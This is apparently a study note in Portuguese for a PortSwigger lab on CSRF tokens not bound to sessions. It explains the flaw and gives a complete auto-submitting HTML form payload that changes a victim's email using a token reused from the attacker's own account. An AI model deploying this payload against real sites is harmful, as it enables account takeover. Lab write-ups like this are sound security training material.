# Lab 04 — CSRF Where Token Is Not Tied to User Session

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-not-tied-to-user-session
**Categoria:** CSRF

## Objetivo

Usar token CSRF de uma conta para atacar outra conta.

## Vulnerabilidade

A aplicação gera tokens CSRF válidos que não estão vinculados a nenhuma sessão específica. Um token obtido de uma conta (wiener) pode ser reutilizado em outra conta (carlos). A validação verifica apenas se o token existe no "pool" de tokens válidos, não se pertence à sessão atual.

**Fluxo de exploração:**
```
1. Atacante faz login como wiener → obtém token CSRF válido
2. Atacante não consome o token (não faz a ação de mudança)
3. Atacante embute esse token no exploit
4. Vítima (carlos) acessa o exploit → token do atacante é aceito para a sessão da vítima
```

## Passos para resolver

1. Fazer login como `wiener:peter`
2. Navegar para página de mudança de e-mail → abrir o formulário
3. Copiar o valor do token CSRF do campo oculto (sem submeter o formulário)
4. Fazer logout
5. Inserir o token capturado no exploit e entregar à vítima

## Exploit / Payload

```html
<html>
  <body>
    <form method="POST"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
      <!-- Token obtido da própria conta do atacante (wiener) -->
      <input type="hidden" name="csrf" value="TOKEN_CSRF_DO_ATACANTE_AQUI">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## Por que funciona

O servidor mantém um pool global de tokens CSRF válidos sem associá-los à sessão que os gerou. Ao receber um token, verifica apenas se ele consta no pool — não se foi emitido para aquela sessão específica. Isso rompe o propósito fundamental do token CSRF, que é ser um segredo compartilhado exclusivamente entre o servidor e a sessão do usuário legítimo. O atacante obtém um token válido da própria conta e o embute no exploit destinado à vítima.
